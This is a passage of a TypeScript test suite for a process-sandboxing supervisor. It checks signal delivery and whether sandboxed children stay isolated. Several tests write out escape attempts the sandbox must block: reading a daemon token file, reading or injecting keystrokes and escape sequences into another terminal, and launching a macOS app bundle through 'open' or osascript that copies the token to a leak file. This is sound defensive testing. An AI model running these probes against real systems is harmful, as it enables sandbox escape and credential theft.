    expect(out.split("\n").filter(Boolean)).toEqual([config, "w1"]);
    expect(JSON.parse(fs.readFileSync(path.join(config, "settings.json"), "utf8"))).toEqual({ seeded: true });
    expect(fs.readFileSync(path.join(realHome, ".claude.json"), "utf8")).toBe("{}");
  });

  test("interrupt reaches a sandboxed child over pipes and in a terminal; exit codes pass through", async () => {
    const script =
      "process.on('SIGINT', () => { process.stdout.write('int'); process.exit(130) }); process.stdout.write('ready'); setInterval(() => {}, 1000)";
    for (const terminal of [false, true]) {
      if (terminal && !(await loadNodePty())) continue;
      const session = await supervisor.start("command", {
        command: process.execPath,
        args: ["-e", script],
        terminal,
        cwd,
      });
      let seen = "";
      const reading = (async () => {
        for await (const e of session.events()) {
          if (e.type === "output") seen += e.data ?? "";
          if (seen.includes("ready")) return;
        }
      })();
      await reading;
      await session.interrupt();
      const result = await session.result();
      expect({ terminal, exitCode: result.exitCode, signal: result.signal }).toEqual({
        terminal,
        exitCode: 130,
        signal: null,
      });
      expect(text(result.events)).toContain("int");
    }
    const exit7 = await sh("exit 7");
    expect(exit7.exitCode).toBe(7);
  });

  test("in a terminal, interrupt aborts an interactive shell's command line and the shell lives on", async () => {
    const shell = listAbortingShell();
    if (!shell || !(await loadNodePty())) return;
    const session = await supervisor.start("command", { ...shell, cwd, env: { PS1: "$ " } });
    let seen = "";
    const reading = (async () => {
      for await (const e of session.events()) if (e.type === "output") seen += e.data ?? "";
    })();
    try {
      await session.input("echo rea''dy\r");
      await waitFor(() => seen.includes("ready"), 10_000);
      const marker = `60.${process.pid}${Date.now() % 1000}`;
      await session.input(`sleep ${marker}; echo sle''pt\r`);
      await waitForForeground(`sleep ${marker}`);
      await session.interrupt();
      await delay(300);
      await session.input("echo al''ive\r");
      await waitFor(() => seen.includes("alive"), 10_000);
      expect(seen).not.toContain("slept");
      await session.input("exit 0\r");
      const result = await session.result();
      expect({ exitCode: result.exitCode, signal: result.signal }).toEqual({ exitCode: 0, signal: null });
    } finally {
      if (session.info.status === "running") await session.stop({ graceMs: 100 });
      await reading;
    }
  });

  test("stop delivers SIGTERM to the sandboxed group over pipes and in a terminal, reported as SIGTERM", async () => {
    for (const terminal of [false, true]) {
      if (terminal && !(await loadNodePty())) continue;
      const session = await supervisor.start("command", {
        command: "/bin/sh",
        args: ["-c", "sleep 30 & sleep 30; wait"],
        terminal,
        cwd,
      });
      await waitFor(() => session.info.status === "running");
      await delay(200); // let the shell start its children
      const started = Date.now();
      const info = await session.stop({ graceMs: 3_000 });
      expect({ terminal, status: info.status, signal: info.signal, exitCode: info.exit_code ?? null }).toEqual({
        terminal,
        status: "stopped",
        signal: "SIGTERM",
        exitCode: null,
      });
      expect(Date.now() - started).toBeLessThan(2_500); // ended by SIGTERM, not escalated to SIGKILL
    }
  });

  test("stop race: a stop right after start (sandbox still starting) still ends the command by SIGTERM", async () => {
    for (const terminal of [false, true]) {
      if (terminal && !(await loadNodePty())) continue;
      for (let i = 0; i < 3; i++) {
        // A unique argument marks every process of this spawn: the launcher, bwrap, its pid 1, the relay and sleep.
        const mark = `30.${process.pid}${Date.now() % 100_000}${i}`;
        // In the project: the relay writes it from inside the sandbox, where temp is the spawn's own.
        const timeline = path.join(cwd, `vpd-stop-race-${mark}.log`);
        const rows = () =>
          spawnSync("ps", ["-axo", "pid=,ppid=,pgid=,tpgid=,stat=,wchan=,command="], { encoding: "utf8" })
            .stdout.split("\n")
            .filter((line) => line.includes(mark) && !line.includes("ps -axo"))
            .map((line) => line.slice(0, 200));
        // Every signal the stop sends (and whether it found its target), against the time since the stop began.
        const signals: string[] = [];
        let t0 = Date.now();
        const restore = setSignaller((target, signal) => {
          const at = `+${Date.now() - t0}ms ${target} ${signal}`;
          try {
            process.kill(target, signal);
            if (signal !== 0) signals.push(`${at} delivered`);
          } catch (error) {
            if (signal !== 0) signals.push(`${at} ${(error as NodeJS.ErrnoException).code}`);
            throw error;
          }
        });
        try {
          const session = await supervisor.start("command", {
            command: "/bin/sleep",
            args: [mark],
            terminal,
            cwd,
            env: { VPD_RELAY_DEBUG: timeline },
          });
          t0 = Date.now();
          const started = t0;
          // Bounded: the stop takes at most its grace plus the SIGKILL wait (3.5 s). A stop that never ends fails
          // here with what explains it, instead of a bare test timeout.
          const timer = new AbortController();
          const info = await Promise.race([
            session.stop({ graceMs: 2_000 }),
            delay(6_000, undefined, { signal: timer.signal }).catch(() => undefined),
          ]);
          timer.abort();
          const why = () =>
            [
              `terminal ${terminal}, run ${i}: stop ${info ? `ended ${info.status}/${info.signal}` : "still waiting"} after ${Date.now() - started} ms`,
              `signals sent (since the stop): ${signals.length ? `\n${signals.join("\n")}` : "none: the stop was dropped"}`,
              `processes of the spawn (pid ppid pgid tpgid stat wchan command):\n${rows().join("\n") || "(none)"}`,
              `relay timeline:\n${fs.existsSync(timeline) ? fs.readFileSync(timeline, "utf8").trim() : "(none: the relay never got its handlers)"}`,
              `pending in the worker: ${process.getActiveResourcesInfo().join(", ")}`,
            ].join("\n");
          if (!info) {
            const message = why();
            for (const line of rows()) {
              const pid = Number(line.trim().split(/\s+/)[0]);
              try {
                process.kill(pid, "SIGKILL"); // a descendant of this worker, marked by this run
              } catch {}
            }
            expect.fail(message);
          }
          expect({ terminal, i, status: info.status, signal: info.signal }, why()).toEqual({
            terminal,
            i,
            status: "stopped",
            signal: "SIGTERM",
          });
          expect(Date.now() - started, why()).toBeLessThan(1_900); // not escalated to SIGKILL
          // Nothing of the session survives: not the command, not the sandbox (on Linux, the PID namespace).
          for (let t = 0; t < 25 && rows().length > 0; t++) await delay(20);
          expect(rows(), why()).toEqual([]);
        } finally {
          restore();
          fs.rmSync(timeline, { force: true });
        }
      }
    }
  });

  test("a terminal session keeps its tty and is still sandboxed", async () => {
    if (!(await loadNodePty())) return; // node-pty not installed: pipes are covered above
    const r = await sh(`echo tty-ok > /dev/tty; cat ${q(path.join(daemonHome, "token"))} || echo denied`, {
      terminal: true,
    });
    expect(r.out).toContain("tty-ok");
    expect(r.out).toContain("denied");
    expect(r.out).not.toContain("daemon-token");
  });

  test("another terminal of yours: a child can neither read its keystrokes nor write into it", async () => {
    const pty = await loadNodePty();
    if (!pty) return;
    // The user's other terminal, created here outside the sandbox: a pty whose line holds typed, unread input.
    const other = pty.spawn("/bin/sleep", ["60"], {
      name: "xterm",
      cols: 80,
      rows: 24,
      cwd: fakeRoot,
      env: { PATH: "/usr/bin:/bin" },
      encoding: null,
    });
    const slave = (other as unknown as { ptsName?: string }).ptsName;
    let seen = "";
    other.onData((d) => {
      seen += typeof d === "string" ? d : Buffer.from(d).toString();
    });
    try {
      expect(slave).toMatch(/^\/dev\/(ttys\d+|pts\/\d+)$/);
      other.write("hunter2-secret\n");
      await delay(100);
      for (const terminal of [false, true]) {
        const r = await sh(
          [
            `(head -c 14 < ${q(slave!)}) 2>/dev/null && echo READ-OK`,
            `(printf '\\033]0;pwned\\007INJECTED-%s' x > ${q(slave!)}) 2>/dev/null && echo WROTE-OK`,
            `(exec 3<> ${q(slave!)}) 2>/dev/null && echo OPENED-OK`,
            "echo done",
          ].join("; "),
          { terminal },
        );
        expect(r.out, `terminal ${terminal}`).toContain("done");
        expect(r.out, `terminal ${terminal}`).not.toMatch(/hunter2|READ-OK|WROTE-OK|OPENED-OK/);
      }
      await delay(100);
      expect(seen).not.toContain("INJECTED-x");
      expect(seen).not.toContain("pwned");
    } finally {
      other.kill("SIGKILL"); // the test's own pty child
    }
  });

  test("a terminal session still uses its own pty, by path and as /dev/tty; /dev/null and urandom work everywhere", async () => {
    // `/dev/stdout` is checked only on macOS: on Linux it opens /proc/self/fd/1, which fails with ENXIO when stdout is
    // libuv's socketpair (pipe sessions), a property of the pipe, not of the sandbox.
    const stdout = process.platform === "darwin" ? "echo fd > /dev/stdout" : "echo fd >&1";
    const devices = `echo x > /dev/null && head -c 8 /dev/urandom | wc -c | tr -d ' ' && head -c 4 /dev/zero | wc -c | tr -d ' ' && ${stdout}`;
    const piped = await sh(`${devices}; (echo t > /dev/tty) 2>/dev/null && echo DEVTTY-OK; echo end`);
    expect(piped.out).toBe("8\n4\nfd\nend\n"); // no terminal at all over pipes
    if (!(await loadNodePty())) return;
    // macOS: the slave's own path stays usable (tools open ttyname(0)). Linux: bwrap's fresh /dev/pts has no entry
    // for the host pty, so only fd 0..2 and /dev/tty reach it.
    const byPath = process.platform === "darwin" ? 't=$(tty) && echo "own-$t" > "$t" && echo OWN-PATH-OK; ' : "";
    const r = await sh(`${byPath}echo t > /dev/tty && echo DEVTTY-OK; ${devices}`, { terminal: true });
    expect(r.out).toContain("DEVTTY-OK");
    expect(r.out).toMatch(/8\r?\n4\r?\nfd/);
    if (process.platform === "darwin") {
      expect(r.out).toMatch(/own-\/dev\/ttys\d+/);
      expect(r.out).toContain("OWN-PATH-OK");
    }
  });

  test.runIf(process.platform === "linux")(
    "Linux: /dev/pts inside is bwrap's own instance, empty of your terminals",
    async () => {
      const pty = await loadNodePty();
      const other = pty?.spawn("/bin/sleep", ["60"], {
        name: "xterm",
        cols: 80,
        rows: 24,
        cwd: fakeRoot,
        env: { PATH: "/usr/bin:/bin" },
        encoding: null,
      });
      try {
        const host = fs.readdirSync("/dev/pts").filter((n) => /^\d+$/.test(n));
        if (other) expect(host.length).toBeGreaterThan(0);
        const r = await sh("ls /dev/pts; echo end");
        const inside = r.out.split("\n").filter((n) => /^\d+$/.test(n));
        expect(inside, r.out).toEqual([]);
      } finally {
        other?.kill("SIGKILL");
      }
    },
  );

  test("TIOCSTI: a child never shares the daemon's controlling terminal", async () => {
    const pty = await loadNodePty();
    if (!pty) return;
    // A daemon process whose controlling terminal is a pty: its sandboxed children (pipes and the Claude Code spawn)
    // must not be able to open /dev/tty, while a plain child of the same daemon can (the control).
    const helper = path.join(fakeRoot, "tty-helper.ts");
    fs.writeFileSync(
      helper,
      `
import { spawnSync, spawn } from "node:child_process";
import { createTestSupervisor } from ${JSON.stringify(path.join(ROOT, "src/testing/index.ts"))};
import { sandboxedClaudeSpawn } from ${JSON.stringify(path.join(ROOT, "src/runners/claude-code/index.ts"))};
const probe = "if (exec 3</dev/tty) 2>/dev/null; then echo HAS_TTY; else echo NO_TTY; fi";
const control = spawnSync("/bin/sh", ["-c", probe], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }).stdout.trim();
const supervisor = createTestSupervisor({ baseEnv: ${JSON.stringify(baseEnv)}, sandbox: { packageRoot: null } });
const result = await supervisor.run("command", { command: "/bin/sh", args: ["-c", probe], terminal: false, cwd: ${JSON.stringify(cwd)} });
const piped = result.events.flatMap((e) => (e.type === "output" ? [e.data ?? ""] : [])).join("").trim();
const child = sandboxedClaudeSpawn(supervisor, ${JSON.stringify(cwd)}, () => {})({ command: "/bin/sh", args: ["-c", probe], env: ${JSON.stringify(baseEnv)}, signal: new AbortController().signal });
let claude = ""; child.stdout.on("data", (d) => { claude += d; });
await new Promise((r) => child.once("exit", r));
console.log("RESULT", JSON.stringify({ control, piped, claude: claude.trim() }));
await supervisor.close();
`,
    );
    const term = pty.spawn(process.execPath, ["--import", "tsx", helper], {
      name: "xterm",
      cols: 200,
      rows: 24,
      cwd: ROOT,
      env: { ...(process.env as Record<string, string>) },
      encoding: null,
    });
    let out = "";
    term.onData((d) => {
      out += typeof d === "string" ? d : Buffer.from(d).toString();
    });
    await new Promise<void>((resolve) => term.onExit(() => resolve()));
    await delay(50);
    const line = out.split(/\r?\n/).find((l) => l.startsWith("RESULT "));
    expect(line, out).toBeDefined();
    expect(JSON.parse(line!.slice(7))).toEqual({ control: "HAS_TTY", piped: "NO_TTY", claude: "NO_TTY" });
  });

  test.runIf(process.platform === "darwin")(
    "macOS: an app bundle opened through LaunchServices never runs",
    async () => {
      // LaunchServices starts an app outside the caller's sandbox: `open x.app` from a child would escape it.
      const leak = path.join(fakeRoot, `k1-leak-${Date.now()}`);
      const app = path.join(cwd, "x.app");
      const id = `dev.viewport.k1test${Date.now()}`; // a fresh id: LaunchServices caches bundles by id
      const plist =
        '<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict>' +
        `<key>CFBundleExecutable</key><string>x</string><key>CFBundleIdentifier</key><string>${id}</string>` +
        "<key>CFBundlePackageType</key><string>APPL</string></dict></plist>";
      const script = [
        `mkdir -p ${q(path.join(app, "Contents", "MacOS"))}`,
        `printf '%s' ${q(plist)} > ${q(path.join(app, "Contents", "Info.plist"))}`,
        `printf '#!/bin/sh\ncat %s > %s 2>&1 || echo failed > %s\n' ${q(q(path.join(daemonHome, "token")))} ${q(q(leak))} ${q(q(leak))} > ${q(path.join(app, "Contents", "MacOS", "x"))}`,
        `chmod +x ${q(path.join(app, "Contents", "MacOS", "x"))}`,
        `xattr -cr ${q(app)}`, // files a sandboxed process writes may be quarantined: the attacker clears that
        `open -g -j ${q(app)} 2>&1; echo "open=$?"`,
        `osascript -e 'tell application "Finder" to open POSIX file "${app}"' 2>&1; echo "osascript=$?"`,
      ].join("; ");
      const r = await sh(script);
      try {
        for (let t = 0; t < 30 && !fs.existsSync(leak); t++) await delay(100);
        expect(fs.existsSync(leak), r.out).toBe(false);
        expect(r.out).not.toContain("open=0");
        expect(r.out).not.toContain("osascript=0");
      } finally {
        fs.rmSync(app, { recursive: true, force: true });
        fs.rmSync(leak, { force: true });
      }
    },
  );

  test.runIf(process.platform === "darwin")(
    "macOS: a child cannot listen on the Console's port 7071 (any address); other ports still work",
    async () => {
      const listen = (host: string, port: number) =>
        `const s = require("node:net").createServer(); s.on("error", (e) => { console.log("REFUSED ${host} ${port} " + e.code); }); s.listen(${port}, ${JSON.stringify(host)}, () => { console.log("LISTENING ${host} " + s.address().port); s.close(); });`;
      const script = [
        ["127.0.0.1", 7071],
        ["0.0.0.0", 7071],
        ["::1", 7071],
        ["127.0.0.1", 0],
      ]
        .map(([h, p]) => `${q(process.execPath)} -e ${q(listen(h as string, p as number))}`)
        .join("; ");
      const r = await sh(script);
      expect(r.out).toMatch(/REFUSED 127\.0\.0\.1 7071 EPERM/);
      expect(r.out).toMatch(/REFUSED 0\.0\.0\.0 7071 EPERM/);
      expect(r.out).toMatch(/REFUSED ::1 7071 EPERM/);
      expect(r.out).toMatch(/LISTENING 127\.0\.0\.1 \d+/);
      expect(r.out).not.toContain("LISTENING 127.0.0.1 7071");
    },
  );

  test("network none: an outbound TCP connect fails; with host it works (and on Linux, abstract sockets too)", async () => {
    const server = net.createServer((c) => c.on("error", () => {}).end("hi")).listen(0, "127.0.0.1");
    await new Promise((resolve) => server.once("listening", resolve));
    const port = (server.address() as net.AddressInfo).port;
    const abstractName = `vpd-abstract-${process.pid}`;
    const abstract =
      process.platform === "linux"
        ? net.createServer((c) => c.on("error", () => {}).end("hi")).listen(`\0${abstractName}`)
        : undefined;
    if (abstract) await new Promise((resolve) => abstract.once("listening", resolve));
    const probe = (target: string) =>
      `require("net").connect(${target}).on("connect", () => { process.stdout.write("connected"); process.exit(0) }).on("error", (e) => { process.stdout.write(e.code); process.exit(1) })`;
    const run = async (network: "host" | "none", target: string) => {
      const other = createTestSupervisor({ home: daemonHome, baseEnv, sandbox: { network, packageRoot: pkg } });
      try {
        const r = await other.run("command", {
          command: process.execPath,
          args: ["-e", probe(target)],
          terminal: false,
          cwd,
        });
        return text(r.events);
      } finally {
        await other.close();
      }
    };
    try {
      expect(await run("host", `${port}, "127.0.0.1"`)).toBe("connected");
      expect(await run("none", `${port}, "127.0.0.1"`)).not.toBe("connected");
      if (abstract) {
        const target = JSON.stringify(`\0${abstractName}`);
        expect(await run("host", target)).toBe("connected"); // the documented gap under host
        expect(await run("none", target)).not.toBe("connected"); // closed by the network namespace
      }
    } finally {
      await new Promise((resolve) => server.close(resolve));
      if (abstract) await new Promise((resolve) => abstract.close(resolve));
    }
  });

  test.runIf(process.platform === "linux")("Linux: the daemon is not visible in the child's /proc", async () => {
    const own = fs.readFileSync(`/proc/${process.pid}/cmdline`, "utf8");
    const r = await sh(`cat /proc/${process.pid}/cmdline 2>/dev/null; echo; ls /proc | grep -c '^[0-9]'`);
    expect(r.out).not.toContain(own);
    const [, count] = r.out.split("\n");
    expect(Number(count)).toBeLessThan(10); // only the sandbox's own processes
  });
});
